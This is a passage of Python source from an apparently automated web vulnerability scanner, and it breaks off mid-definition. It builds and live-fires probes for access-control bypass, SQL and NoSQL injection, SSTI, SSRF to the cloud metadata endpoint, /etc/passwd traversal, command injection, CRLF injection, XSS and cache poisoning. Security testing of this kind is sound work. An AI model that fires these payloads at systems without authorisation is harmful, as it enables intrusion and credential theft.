"""Deep lateral-thinking & anti-hallucination reasoning engine connected to Recon.

Compiles orthogonal test hypotheses grounded in BOTH captured HTTP traffic AND
recon intelligence (`attack_surface.json` / `master_endpoints.json` /
`methodology_rag`):
  1. parser_differential  (proxy/backend dot-normalization, X-Original-URL, admin paths)
  2. method_tampering     (HEAD / X-HTTP-Method-Override ACL bypasses)
  3. trust_boundary       (CORS Origin/null, XFF 429 reset, X-Forwarded-Host unkeyed reflection)
  4. type_and_encoding    (OAuth @ userinfo, hidden JS-param XSS canary, NoSQL bracket probe)
  5. methodology_rag      (untested playbook rules compiled into verified YAML probes)

Every hypothesis is executed live via yaml_probe (with soft-404 negative controls),
persisted to `thinking_trace.json`, and NEVER claimed unless HTTP evidence confirms it.
"""
from __future__ import annotations

import json
import os
import time
from dataclasses import asdict, dataclass, field
from typing import Any, Optional
from urllib.parse import urljoin, urlparse

from core.models import Confidence, Finding, FlowRecord, Identity, Severity, dump_json
from engine.yaml_probe import execute_probe


@dataclass
class ThinkingStep:
    lens: str
    category: str
    hypothesis: str
    target_path: str
    verdict: str                    # "confirmed" | "rejected" | "skipped"
    detail: str = ""
    timestamp: float = field(default_factory=time.time)


def _load_surface(run_dir: str) -> dict[str, Any]:
    path = os.path.join(run_dir, "attack_surface.json")
    if not os.path.isfile(path):
        return {}
    try:
        with open(path) as f:
            d = json.load(f)
        return d if isinstance(d, dict) else {}
    except Exception:
        return {}


def _recon_admin_fallback_paths(endpoints: list | None, surface: dict[str, Any] | None) -> list[str]:
    """Extract high-value admin/internal paths discovered by recon for fallback probing."""
    paths: list[str] = []
    seen: set[str] = set()
    for t in (surface or {}).get("top_targets") or []:
        tags = {str(x).lower() for x in (t.get("tags") or [])}
        u = t.get("url_template") or ""
        if u and "{" not in u and (tags & {"admin_surface", "auth", "idor_candidate"}):
            p = urlparse(u).path or u
            if p.startswith("/") and p not in seen:
                seen.add(p)
                paths.append(p)
    for ep in endpoints or []:
        if len(paths) >= 6:
            break
        tags = {str(x).lower() for x in (ep.get("tags") if isinstance(ep, dict) else getattr(ep, "tags", []) or [])}
        u = ep.get("url_template", "") if isinstance(ep, dict) else getattr(ep, "url_template", "")
        if u and "{" not in u and (tags & {"admin_surface", "auth"}):
            p = urlparse(u).path or u
            if p.startswith("/") and p not in seen:
                seen.add(p)
                paths.append(p)
    return paths[:6]


def _compile_lens_hypotheses(
    flows: list[FlowRecord],
    already_found_cats: set[str],
    llm=None,
    *,
    surface: dict[str, Any] | None = None,
    endpoints: list | None = None,
) -> list[tuple[str, str, str, dict[str, Any]]]:
    """Build concrete, target-tailored `(lens, category, hypothesis, probe_spec)` tuples
    grounded in observed FlowRecords + Recon `attack_surface.json`."""
    specs: list[tuple[str, str, str, dict[str, Any]]] = []
    surface = surface or {}
    has_401_403 = any(fr.status in (401, 403) for fr in flows)
    has_oauth = any("authorize" in (fr.url or "").lower() for fr in flows)
    has_get_queries = any(fr.method.upper() == "GET" and "?" in (fr.url or "") for fr in flows)
    has_auth_post = any(
        fr.method.upper() == "POST"
        and any(k in (fr.path or "").lower() for k in ("login", "auth", "otp", "mfa", "verify"))
        for fr in flows
    )
    has_json_post = any(
        fr.method.upper() == "POST"
        and (
            any(k.lower() == "content-type" and "json" in v.lower() for k, v in (fr.req_headers or {}).items())
            or (fr.req_body or "").lstrip().startswith("{")
        )
        for fr in flows
    )
    has_graphql = any("graphql" in (fr.path or "").lower() for fr in flows)
    has_file_upload = any(
        "multipart" in (fr.req_headers or {}).get("content-type", "").lower()
        for fr in flows
    )
    has_url_params = any(
        fr.method.upper() in ("POST", "PUT", "PATCH")
        and any(k in (fr.req_body or "").lower() for k in ("url=", "uri=", "path=", "redirect", "callback", "dest", "target", "link"))
        for fr in flows
    )
    recon_admin = _recon_admin_fallback_paths(endpoints, surface)
    js_params = [str(p) for p in (surface.get("js_params") or []) if isinstance(p, str) and p][:3]
    tech_profile = surface.get("tech_profile") or {}
    waf_cdn = list(tech_profile.get("waf_cdn") or [])
    frameworks = {str(fw).lower() for fw in (tech_profile.get("frameworks") or [])}
    server_headers = tech_profile.get("server_headers") or {}
    discovered_specs = surface.get("discovered_specs") or []

    # Lens 1: Parser differential (path tricks, double-encoding, header override)
    if has_401_403 or recon_admin:
        path_spec: dict[str, Any] = {
            "target": "flows", "methods": ["GET", "HEAD"], "max_targets": 6,
            "path_variants": ["/%2e%2e/{trimmed}", "/..;/{trimmed}", "/public/../{trimmed}", "/{trimmed}/."],
            "expect": {"status_in": [200], "negative_control": True},
        }
        if not has_401_403 and recon_admin:
            path_spec["fallback_paths"] = recon_admin
        specs.append((
            "parser_differential", "access-control",
            "Proxy/WAF and backend may normalize encoded dots or semicolon segments differently on protected routes"
            + (f" (behind {','.join(waf_cdn)})" if waf_cdn else ""),
            path_spec,
        ))
        hdr_spec: dict[str, Any] = {
            "target": "flows", "methods": ["GET"], "max_targets": 6,
            "inject_headers": [{"X-Original-URL": "{path}"}, {"X-Rewrite-URL": "{path}"}],
            "expect": {"status_in": [200], "negative_control": True},
        }
        if not has_401_403 and recon_admin:
            hdr_spec["fallback_paths"] = recon_admin
        specs.append((
            "parser_differential", "access-control",
            "Backend middleware may honor X-Original-URL / X-Rewrite-URL or Next.js x-middleware-subrequest (CVE-2025-29927)",
            hdr_spec,
        ))
        mw_spec: dict[str, Any] = {
            "target": "flows", "methods": ["GET"], "max_targets": 4,
            "inject_headers": [
                {"X-Middleware-Subrequest": "middleware:middleware:middleware:middleware:middleware"},
                {"Authorization": "Bearer null"},
            ],
            "expect": {"status_in": [200], "negative_control": True},
        }
        if not has_401_403 and recon_admin:
            mw_spec["fallback_paths"] = recon_admin
        specs.append((
            "parser_differential", "access-control",
            "Protected route may bypass auth on Next.js X-Middleware-Subrequest or `Bearer null` token truthiness",
            mw_spec,
        ))
        hbh_spec: dict[str, Any] = {
            "target": "flows", "methods": ["GET"], "max_targets": 4,
            "inject_headers": [
                {"Connection": "close, X-Forwarded-For"},
                {"Connection": "close, X-Real-IP, True-Client-IP"},
                {"CF-Connecting-IP": "127.0.0.1"},
                {"Fastly-Client-IP": "127.0.0.1"},
                {"X-Forwarded-Scheme": "https"},
                {"Front-End-Https": "on"},
            ],
            "expect": {"status_in": [200], "negative_control": True},
        }
        if not has_401_403 and recon_admin:
            hbh_spec["fallback_paths"] = recon_admin
        specs.append((
            "parser_differential", "access-control",
            "Proxy hop-by-hop `Connection` header stripping or CDN/scheme special headers (`CF-Connecting-IP`, `Front-End-Https`, `X-Forwarded-Scheme`) may fail-open ACL",
            hbh_spec,
        ))

    # Lens 2: Method tampering (verb switch + override headers)
    if has_401_403:
        specs.append((
            "method_tampering", "access-control",
            "ACL middleware may only check GET/POST and pass HEAD or X-HTTP-Method-Override",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 5,
                "method": "HEAD",
                "expect": {"status_in": [200], "negative_control": True},
            },
        ))
        specs.append((
            "method_tampering", "access-control",
            "Endpoint may accept X-HTTP-Method-Override / X-Method-Override to bypass verb ACL",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 5,
                "inject_headers": [{"X-HTTP-Method-Override": "GET"}, {"X-Method-Override": "POST"}],
                "expect": {"status_in": [200], "negative_control": True},
            },
        ))

    # Lens 3: Trust boundary (Origin, Host/XFH, XFF rate-limit)
    if "cors" not in already_found_cats and flows:
        specs.append((
            "trust_boundary", "cors",
            "API may dynamically reflect Origin header or trust null origin with credentials",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 5,
                "inject_headers": [{"Origin": "https://evil.example"}],
                "expect": {
                    "status_in": [200],
                    "header_contains": {
                        "access-control-allow-origin": "evil.example",
                        "access-control-allow-credentials": "true",
                    },
                    "negative_control": True,
                },
            },
        ))
    if "host-header-injection" not in already_found_cats and flows:
        specs.append((
            "trust_boundary", "host-header-injection",
            "Application or edge proxy may reflect unkeyed X-Forwarded-Host / X-Host into rendered links",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 4,
                "inject_headers": [{"X-Forwarded-Host": "ar-xfh-probe.example"}],
                "expect": {"status_in": [200, 302], "body_regex": "ar-xfh-probe\\.example", "negative_control": True},
            },
        ))
    if has_oauth and "oauth-redirect" not in already_found_cats:
        specs.append((
            "type_and_encoding", "oauth-redirect",
            "OAuth authorize endpoint may accept @ userinfo or subdomain suffix redirect_uri confusion",
            {
                "target": "authorize", "methods": ["GET"], "max_targets": 3,
                "inject_params": [{"redirect_uri": "https://trusted.example@evil.example/cb"}],
                "expect": {
                    "status_in": [301, 302, 303, 307],
                    "header_contains": {"location": "evil.example"},
                    "negative_control": True,
                },
            },
        ))

    # Lens 4: Type & encoding + Recon JS parameter mining
    if "xss" not in already_found_cats and js_params and flows:
        specs.append((
            "type_and_encoding", "xss",
            f"Recon-mined JS parameters ({', '.join(js_params)}) may reflect canary unsanitized on GET routes",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 4,
                "inject_params": [{jp: "ar7k9z_probe"} for jp in js_params],
                "expect": {"status_in": [200], "body_regex": "ar7k9z_probe", "negative_control": True},
            },
        ))
    if "nosqli" not in already_found_cats and has_get_queries:
        specs.append((
            "type_and_encoding", "nosqli",
            "GET query parser may deserialize bracket notation ($ne) into NoSQL operator",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 3,
                "inject_params": [{"q[$ne]": "__ar_impossible_9x__"}],
                "expect": {"status_in": [200], "min_length": 20, "negative_control": True},
            },
        ))
        specs.append((
            "type_and_encoding", "nosqli",
            "Mongoose `.populate()` match smuggling may execute nested `[match][$where]` JS predicate",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 3,
                "inject_params": [{"q[match][$where]": "1==1"}],
                "expect": {"status_in": [200], "min_length": 20, "negative_control": True},
            },
        ))
    if "nosqli" not in already_found_cats and has_json_post:
        specs.append((
            "type_and_encoding", "nosqli",
            "MongoDB JSON endpoint may evaluate injected aggregation `$expr` comparison",
            {
                "target": "flows", "methods": ["POST"], "max_targets": 3,
                "raw_body": '{"$expr":{"$eq":[1,1]}}',
                "expect": {"status_in": [200], "min_length": 20, "negative_control": True},
            },
        ))

    has_429_auth = any(
        fr.status == 429 and fr.method.upper() == "POST"
        and any(k in (fr.path or "").lower() for k in ("login", "auth", "otp", "mfa", "verify"))
        for fr in flows
    )
    if has_429_auth and "mfa" not in already_found_cats:
        specs.append((
            "trust_boundary", "mfa",
            "Rate-limited (429) auth/OTP endpoint may accept spoofed client-IP / Hop-by-Hop headers to reset limiter",
            {
                "target": "flows", "methods": ["POST"], "path_regex": r"(?i)(login|otp|mfa|2fa|verify)",
                "max_targets": 3,
                "inject_headers": [
                    {"X-Forwarded-For": "127.0.0.9"},
                    {"True-Client-IP": "127.0.0.9"},
                    {"CF-Connecting-IP": "127.0.0.9"},
                    {"Fastly-Client-IP": "127.0.0.9"},
                    {"X-Azure-ClientIP": "127.0.0.9"},
                    {"Connection": "close, X-Forwarded-For"},
                ],
                "expect": {"status_in": [200], "negative_control": True},
            },
        ))

    # Lens 5: Methodology RAG — surface hints from playbooks not yet found
    try:
        from learning import methodology_rag
        for cat in ("oauth-par-jar-dpop", "api-auth-bypass", "jwt", "host-header-injection"):
            if cat in already_found_cats:
                continue
            for rule in methodology_rag.rules_for(cat)[:2]:
                step_txt = (rule.get("step") or "").lower()
                if "x-forwarded-host" in step_txt and has_auth_post:
                    specs.append((
                        "methodology_rag", "password-reset",
                        f"Playbook rule ({cat}): test X-Forwarded-Host header trust",
                        {
                            "target": "flows", "methods": ["POST"],
                            "path_regex": r"(?i)(reset|forgot|password)", "max_targets": 2,
                            "inject_headers": [{"X-Forwarded-Host": "evil.example"}],
                            "expect": {"status_in": [200], "body_regex": "evil\\.example", "negative_control": True},
                        },
                    ))
    except Exception:
        pass

    # ── Lens 6: SQL Injection (error-based canary + boolean differential) ──
    if "injection-sqli-nosqli" not in already_found_cats and has_get_queries:
        specs.append((
            "type_and_encoding", "injection-sqli-nosqli",
            "GET parameter may pass unsanitized to SQL query producing DBMS error on single-quote",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 5,
                "inject_params": [{"id": "1'"}],
                "expect": {
                    "status_in": [200, 500],
                    "body_regex": r"(?i)(sql\s*syntax|mysql|postgresql|sqlite|ORA-\d|ODBC|unclosed\s+quotation)",
                    "negative_control": True,
                },
            },
        ))
        specs.append((
            "type_and_encoding", "injection-sqli-nosqli",
            "Boolean differential: `1 AND 1=1` returns normal while `1 AND 1=2` diverges",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 4,
                "inject_params": [{"id": "1 AND 1=1"}],
                "expect": {
                    "status_in": [200],
                    "length_similar_to_baseline": True,
                    "negative_control": True,
                },
            },
        ))
    if "injection-sqli-nosqli" not in already_found_cats and has_json_post:
        specs.append((
            "type_and_encoding", "injection-sqli-nosqli",
            "JSON POST body value may pass to SQL without parameterized query",
            {
                "target": "flows", "methods": ["POST"], "max_targets": 4,
                "inject_params": [{"search": "ar7test'--"}],
                "expect": {
                    "status_in": [200, 500],
                    "body_regex": r"(?i)(sql\s*syntax|mysql|postgresql|sqlite|ORA-\d|unclosed\s+quotation)",
                    "negative_control": True,
                },
            },
        ))
    if "injection-sqli-nosqli" not in already_found_cats and flows:
        specs.append((
            "trust_boundary", "injection-sqli-nosqli",
            "Logged HTTP header (`X-Forwarded-For`) may trigger unsanitized DBMS syntax error",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 3,
                "inject_headers": [{"X-Forwarded-For": "127.0.0.1'"}],
                "expect": {
                    "status_in": [200, 500],
                    "body_regex": r"(?i)(sql\s*syntax|mysql|postgresql|sqlite|ORA-\d|PrismaClient|Sequelize)",
                    "negative_control": True,
                },
            },
        ))

    # ── Lens 7: SSTI (polyglot template probe) ──
    if "ssti" not in already_found_cats and has_get_queries:
        engine_hint = ""
        if frameworks & {"django", "jinja", "flask"}:
            engine_hint = " (Jinja2/Django detected)"
        elif frameworks & {"spring", "thymeleaf"}:
            engine_hint = " (Thymeleaf/Spring detected)"
        elif frameworks & {"express", "pug", "ejs", "nunjucks"}:
            engine_hint = " (Node template engine detected)"
        specs.append((
            "type_and_encoding", "ssti",
            f"Template engine may evaluate injected math expression in GET parameter{engine_hint}",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 4,
                "inject_params": [{"q": "{{7*7}}"}],
                "expect": {
                    "status_in": [200],
                    "body_regex": r"49",
                    "body_not_regex": r"\{\{7\*7\}\}",
                    "negative_control": True,
                },
            },
        ))

    # ── Lens 8: SSRF (URL/redirect param -> cloud metadata) ──
    if "ssrf" not in already_found_cats and has_url_params:
        specs.append((
            "trust_boundary", "ssrf",
            "URL parameter may follow server-side redirect to cloud metadata endpoint",
            {
                "target": "flows", "methods": ["POST", "GET"], "max_targets": 4,
                "path_regex": r"(?i)(url|fetch|proxy|preview|webhook|callback|import|load)",
                "inject_params": [{"url": "http://169.254.169.254/latest/meta-data/"}],
                "expect": {
                    "status_in": [200],
                    "body_regex": r"(?i)(ami-id|instance-id|iam|security-credentials)",
                    "negative_control": True,
                },
            },
        ))

    # ── Lens 9: Web Cache Poisoning (unkeyed header reflection) ──
    if "web-cache-poisoning" not in already_found_cats and flows:
        specs.append((
            "trust_boundary", "web-cache-poisoning",
            "CDN may cache response containing reflected unkeyed X-Forwarded-Host header"
            + (f" (CDN: {','.join(waf_cdn)})" if waf_cdn else ""),
            {
                "target": "flows", "methods": ["GET"], "max_targets": 4,
                "inject_headers": [
                    {"X-Forwarded-Host": "ar-cache-probe.example"},
                    {"X-HTTP-Host-Override": "ar-cache-probe.example"},
                    {"Forwarded": "host=ar-cache-probe.example"},
                ],
                "expect": {
                    "status_in": [200],
                    "body_regex": r"ar-cache-probe\.example",
                    "negative_control": True,
                },
            },
        ))
        specs.append((
            "trust_boundary", "web-cache-poisoning",
            "Unkeyed prefix/scheme/hop-by-hop special headers (`X-Forwarded-Prefix`, `X-Forwarded-Scheme`, `Connection: close, X-Forwarded-Host`) may alter cached response",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 4,
                "inject_headers": [
                    {"X-Forwarded-Prefix": "/__ar_prefix__"},
                    {"X-Forwarded-Scheme": "http"},
                    {"Front-End-Https": "off"},
                ],
                "expect": {
                    "status_in": [200, 301, 302, 307],
                    "body_regex": r"__ar_prefix__",
                    "negative_control": True,
                },
            },
        ))
        specs.append((
            "trust_boundary", "web-cache-poisoning",
            "Path delimiter confusion may serve different content under cached URL",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 3,
                "path_variants": ["{path}%23.css", "{path}%3B.js", "{path}/.css"],
                "expect": {
                    "status_in": [200],
                    "body_regex": r"(?i)(<html|<!doctype|<script|<link)",
                    "negative_control": True,
                },
            },
        ))

    # ── Lens 10: CSRF (token omission on state-changing POST) ──
    if "csrf" not in already_found_cats and has_json_post:
        specs.append((
            "trust_boundary", "csrf",
            "State-changing POST may accept request without CSRF token or with weakened Content-Type",
            {
                "target": "flows", "methods": ["POST"], "max_targets": 4,
                "path_regex": r"(?i)(settings|update|profile|password|delete|transfer|create|add|remove)",
                "inject_headers": [{"Content-Type": "text/plain"}],
                "expect": {
                    "status_in": [200, 201, 204],
                    "negative_control": True,
                },
            },
        ))

    # ── Lens 11: Prototype Pollution (JSON merge __proto__) ──
    if "prototype-pollution" not in already_found_cats and has_json_post:
        specs.append((
            "type_and_encoding", "prototype-pollution",
            "JSON merge endpoint may allow __proto__ pollution via nested object injection",
            {
                "target": "flows", "methods": ["POST", "PUT", "PATCH"], "max_targets": 4,
                "path_regex": r"(?i)(settings|config|preferences|profile|update|merge)",
                "raw_body": '{"__proto__":{"ar_polluted":"true"}}',
                "expect": {
                    "status_in": [200, 201, 204],
                    "body_not_regex": r"(?i)(invalid|rejected|blocked|__proto__.*not\s+allowed)",
                    "negative_control": True,
                },
            },
        ))

    # ── Lens 12: GraphQL (introspection + batching) ──
    if has_graphql and "graphql" not in already_found_cats:
        specs.append((
            "type_and_encoding", "graphql",
            "GraphQL introspection may be enabled exposing full schema to unauthenticated users",
            {
                "target": "graphql", "methods": ["POST"], "max_targets": 2,
                "raw_body": '{"query":"{ __schema { types { name } } }"}',
                "expect": {
                    "status_in": [200],
                    "body_regex": r"__schema",
                    "negative_control": True,
                },
            },
        ))

    # ── Lens 13: Stack-specific hypotheses from tech profile ──
    if frameworks & {"react", "next", "nextjs"} and "xss" not in already_found_cats:
        specs.append((
            "stack_specific", "xss",
            "React/Next.js dangerouslySetInnerHTML or SSR hydration may render unsanitized user input",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 3,
                "inject_params": [{jp: '<img src=x onerror=ar7k9z>'} for jp in (js_params or ["q"])[:2]],
                "expect": {
                    "status_in": [200],
                    "body_regex": r"onerror=ar7k9z",
                    "body_not_regex": r"&lt;img",
                    "negative_control": True,
                },
            },
        ))
    if frameworks & {"spring", "springboot"} and "access-control" not in already_found_cats:
        specs.append((
            "stack_specific", "access-control",
            "Spring Boot actuator endpoints may be exposed without authentication",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 1,
                "fallback_paths": ["/actuator", "/actuator/env", "/actuator/health", "/actuator/mappings"],
                "expect": {
                    "status_in": [200],
                    "body_regex": r"(?i)(status.*UP|spring|actuator|beans|mappings)",
                    "negative_control": True,
                },
            },
        ))
    if frameworks & {"express", "node", "koa", "fastify"} and "prototype-pollution" not in already_found_cats:
        specs.append((
            "stack_specific", "prototype-pollution",
            "Node.js/Express object merge (qs, lodash.merge) may accept constructor.prototype pollution",
            {
                "target": "flows", "methods": ["POST", "PUT"], "max_targets": 3,
                "raw_body": '{"constructor":{"prototype":{"ar_polluted":"1"}}}',
                "expect": {
                    "status_in": [200, 201, 204],
                    "body_not_regex": r"(?i)(invalid|blocked|constructor.*not\s+allowed)",
                    "negative_control": True,
                },
            },
        ))

    # ── Lens 14: File upload MIME confusion ──
    if has_file_upload and "file-upload" not in already_found_cats:
        specs.append((
            "type_and_encoding", "file-upload",
            "File upload may accept SVG/HTML MIME type leading to stored XSS on upload domain",
            {
                "target": "flows", "methods": ["POST"], "max_targets": 2,
                "path_regex": r"(?i)(upload|attach|import|file|media|image|asset)",
                "inject_headers": [{"Content-Type": "image/svg+xml"}],
                "expect": {
                    "status_in": [200, 201],
                    "negative_control": True,
                },
            },
        ))

    # ── Lens 15: HackTricks Multi-Context Shotgun Polyglot & Deep LFI/CRLF PoC Triage ──
    if has_get_queries and ("ssti" not in already_found_cats or "xss" not in already_found_cats):
        specs.append((
            "polyglot_shotgun", "ssti",
            "Multi-context benign polyglot may uncover mixed-delimiter SSTI (`{{1337*3}}[1337*3]${1337*3}`) or unencoded markup",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 4,
                "inject_params": [{"q": "ar7{{1337*3}}${1337*3}<%= 1337*3 %>#{1337*3}[1337*3]z"}],
                "expect": {
                    "status_in": [200],
                    "body_regex": r"(ar74011|4011)",
                    "negative_control": True,
                },
            },
        ))
    if "path-traversal" not in already_found_cats and has_get_queries:
        specs.append((
            "polyglot_shotgun", "path-traversal",
            "Deep 6-level traversal, file:// scheme, or null-byte suffix may read OS files past shallow checks",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 3,
                "path_regex": r"(?i)(file|doc|download|template|view|include|report|asset)",
                "inject_params": [{"file": "../../../../../../etc/passwd"}, {"file": "file:///etc/passwd"}],
                "expect": {
                    "status_in": [200],
                    "body_regex": r"root:[x*]:0:0:",
                    "negative_control": True,
                },
            },
        ))

    # ── Lens 16: CRLF Header Injection & UTF-8 Unicode Line-Break Bypass ──
    if "crlf-injection" not in already_found_cats and (has_get_queries or flows):
        specs.append((
            "parser_differential", "crlf-injection",
            "Query param or URL path may allow CRLF (`%0d%0a`) or UTF-8 downcast (`%E5%98%8D%E5%98%8A`) response header injection",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 4,
                "path_variants": ["{path}/%E5%98%8D%E5%98%8AX-Janus-CRLF:%20ar7k9z_crlf"],
                "inject_params": [
                    {"next": "\r\nX-Janus-CRLF: ar7k9z_crlf"},
                    {"url": "\u560d\u560aX-Janus-CRLF: ar7k9z_crlf"},
                ],
                "expect": {
                    "status_in": [200, 301, 302, 303, 307],
                    "header_contains": {"x-janus-crlf": "ar7k9z_crlf"},
                    "negative_control": True,
                },
            },
        ))

    # ── Lens 17: OS Command Injection, HackTricks IFS Bypass & Argument Flag Injection ──
    has_cmd_surface = any(
        any(k in (fr.url or "").lower() for k in ("/ping", "/dig", "/nslookup", "/convert", "/ffmpeg", "/exec", "/git", "/curl", "/tar", "/diag", "cmd=", "host=", "repo="))
        for fr in flows
    )
    if "command-surface" not in already_found_cats and (has_cmd_surface or has_get_queries):
        specs.append((
            "parser_differential", "command-surface",
            "Utility endpoint/param may evaluate shell concatenation, `${IFS}` bypass, or CLI `--help` option flags",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 4,
                "path_regex": r"(?i)(ping|dig|nslookup|traceroute|convert|ffmpeg|exec|shell|git|curl|tar|rsync|ssh|diag|export)",
                "inject_params": [
                    {"cmd": ";echo ar7k9z''_cmd9x;"},
                    {"host": "ar7k9z$(echo _cmd9x)"},
                    {"q": ";{printf,ar7k9z%s,_cmd9x};"},
                ],
                "expect": {
                    "status_in": [200],
                    "body_regex": r"ar7k9z_cmd9x",
                    "body_not_regex": r"(?:\$\(echo|''_cmd9x|\{printf,)",
                    "negative_control": True,
                },
            },
        ))
        specs.append((
            "parser_differential", "command-surface",
            "Non-shell execve utility wrapper may honor leading `--help` / invalid flag arguments (CWE-88)",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 3,
                "path_regex": r"(?i)(git|curl|tar|rsync|ssh|find|convert|ffmpeg|ping|dig)",
                "inject_params": [{"url": "--help"}, {"file": "--ar-invalid-flag-9x"}],
                "expect": {
                    "status_in": [200, 400, 422, 500],
                    "body_regex": r"(?i)(usage:\s+\S+|unrecognized option|unknown option|options:)",
                    "negative_control": True,
                },
            },
        ))

    # ── Lens 18: Client-Side Path Traversal (CSPT) & Zere Cache Deception ATO ──
    if "cspt" not in already_found_cats and (surface.get("cspt_sinks") or has_get_queries or flows):
        specs.append((
            "parser_differential", "cspt",
            "Frontend route/hydration parameter may pass unencoded `../` into `fetch()`/`axios` path construction (CSPT)",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 4,
                "inject_params": [{"id": "../ar7k9z_cspt"}, {"slug": "..;/ar7k9z_cspt"}],
                "expect": {
                    "status_in": [200],
                    "body_regex": r"(?:fetch|axios|xhr\.open|hx-get|data-url|apiUrl)[^\n<]{0,180}\.\.[;/]ar7k9z_cspt",
                    "negative_control": True,
                },
            },
        ))

    # Deduplicate specs cleanly by `(category, hypothesis)` while keeping order
    return specs


def _sanitize_llm_probe_spec(spec: Any) -> dict[str, Any] | None:
    """Strictly bound LLM-proposed yaml_probe specs to non-destructive, verified assertions."""
    if not isinstance(spec, dict):
        return None
    target = spec.get("target", "flows")
    if target not in ("flows", "authorize", "token", "graphql"):
        return None
    raw_methods = spec.get("methods") or ["GET"]
    methods = [str(m).upper() for m in raw_methods if str(m).upper() in ("GET", "HEAD", "POST")][:3]
    if not methods:
        return None
    expect = spec.get("expect")
    if not isinstance(expect, dict) or not expect:
        return None
    clean: dict[str, Any] = {
        "target": target,
        "methods": methods,
        "max_targets": min(max(int(spec.get("max_targets", 3) or 3), 1), 4),
        "expect": dict(expect),
    }
    if 101 not in (expect.get("status_in") or []):
        clean["expect"].setdefault("negative_control", True)
    for k in ("path_regex", "inject_headers", "inject_params", "path_variants", "raw_body", "method"):
        if k in spec and spec[k]:
            if k == "method" and str(spec[k]).upper() not in ("GET", "HEAD", "POST"):
                continue
            if k == "raw_body" and len(str(spec[k])) > 1200:
                continue
            clean[k] = spec[k]
    if isinstance(spec.get("fallback_paths"), list) and spec["fallback_paths"]:
        clean["fallback_paths"] = [str(p) for p in spec["fallback_paths"][:4] if str(p).startswith("/")]
    return clean


def cross_pollinate_hypotheses(
    flows: list[FlowRecord],
    existing_findings: list[Finding],
    *,
    surface: dict[str, Any] | None = None,
    endpoints: list | None = None,
) -> list[tuple[str, str, str, dict[str, Any]]]:
    """Mix 2+ orthogonal vulnerability primitives (and weak/near-miss signals) to
    synthesize brand-new hybrid attack hypotheses grounded in live observed traffic."""
    specs: list[tuple[str, str, str, dict[str, Any]]] = []
    surface = surface or {}
    found_cats = {f.category for f in (existing_findings or [])}
    has_401_403 = any(fr.status in (401, 403) for fr in flows)
    has_get_queries = any(fr.method.upper() == "GET" and "?" in (fr.url or "") for fr in flows)
    has_post = any(fr.method.upper() in ("POST", "PUT", "PATCH") for fr in flows)
    has_json_post = any(fr.method.upper() in ("POST", "PUT", "PATCH") and (fr.req_body or "").lstrip().startswith("{") for fr in flows)
    has_graphql = any("graphql" in (fr.path or "").lower() or "/gql" in (fr.path or "").lower() for fr in flows)
    has_oauth = any("authorize" in (fr.url or "").lower() for fr in flows)
    has_cacheable = any(
        any(h in (k.lower()) for k in (fr.resp_headers or {}) for h in ("cache-control", "x-cache", "age", "cf-cache-status"))
        for fr in flows
    )
    has_html = any("html" in str((fr.resp_headers or {}).get("content-type", "") or (fr.resp_headers or {}).get("Content-Type", "")).lower() for fr in flows)
    has_xml = any("xml" in str((fr.req_headers or {}).get("content-type", "")).lower() or "<?xml" in (fr.req_body or "").lower() for fr in flows)
    recon_admin = _recon_admin_fallback_paths(endpoints, surface)

    # Mix 1: Web Cache Poisoning + CORS Origin Reflection -> Cached Cross-Origin Data Exfil
    if has_cacheable and ("cors" in found_cats or "web-cache-poisoning" in found_cats or flows):
        specs.append((
            "cross_mix:cache_cors",
            "cors",
            "Mix Cacheability + Origin trust: cacheable API may poison CDN with attacker Access-Control-Allow-Origin",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 4,
                "inject_headers": [{"Origin": "https://evil.ar7k9z.example"}],
                "expect": {
                    "status_in": [200],
                    "header_contains": {"access-control-allow-origin": "evil.ar7k9z.example"},
                    "negative_control": True,
                },
            },
        ))

    # Mix 2: Host Header / Unkeyed Cache Poisoning + XSS Attribute Breakout
    if (has_html or "host-header-injection" in found_cats or "web-cache-poisoning" in found_cats) and flows:
        specs.append((
            "cross_mix:host_cache_xss",
            "host-header-injection",
            "Mix Unkeyed Host/XFH + HTML Attribute Injection: probe quote breakout via X-Forwarded-Host on reflected links",
            {
                "target": "flows", "methods": ["GET"], "max_targets": 4,
                "inject_headers": [{"X-Forwarded-Host": 'evil.ar7k9z.example" ar-mix="1'}],
                "expect": {
                    "status_in": [200],
                    "body_regex": r'evil\.ar7k9z\.example"\s*ar-mix="1',
                    "negative_control": True,
                },
            },
        ))

    # Mix 3: 403 Path/Middleware Bypass + Mass Assignment / Authz Privilege Override
    if has_401_403 or recon_admin or "access-control" in found_cats:
        mw_json_spec: dict[str, Any] = {
            "target": "flows", "methods": ["GET", "POST"], "max_targets": 4,
            "inject_headers": [
                {"X-Middleware-Subrequest": "middleware:middleware:middleware:middleware:middleware", "X-Original-URL": "{path}"},
                {"X-Original-URL": "{path}?id=1'"},
            ],
            "expect": {"status_in": [200, 500], "body_regex": r"(?i)(admin|sql\s*syntax|mysql|postgresql|sqlite)", "negative_control": True},
        }
        if not has_401_403 and recon_admin:
            mw_json_spec["fallback_paths"] = recon_admin
        specs.append((
            "cross_mix:bypass_to_sqli_admin",
            "access-control",
            "Mix Edge 403 Header Bypass + Backend Route/SQLi: route injection & admin access through X-Original-URL / X-Middleware-Subrequest",
            mw_json_spec,
        ))

    # Mix 4: GraphQL + CSRF/GET Downgrade + Introspection Bypass
    if has_graphql:
        specs.append((
            "cross_mix:graphql_get_csrf",
            "graphql",
            "Mix GraphQL + CSRF GET-Method Downgrade: /graphql may accept GET ?query= without CSRF/CORS preflight",
            {
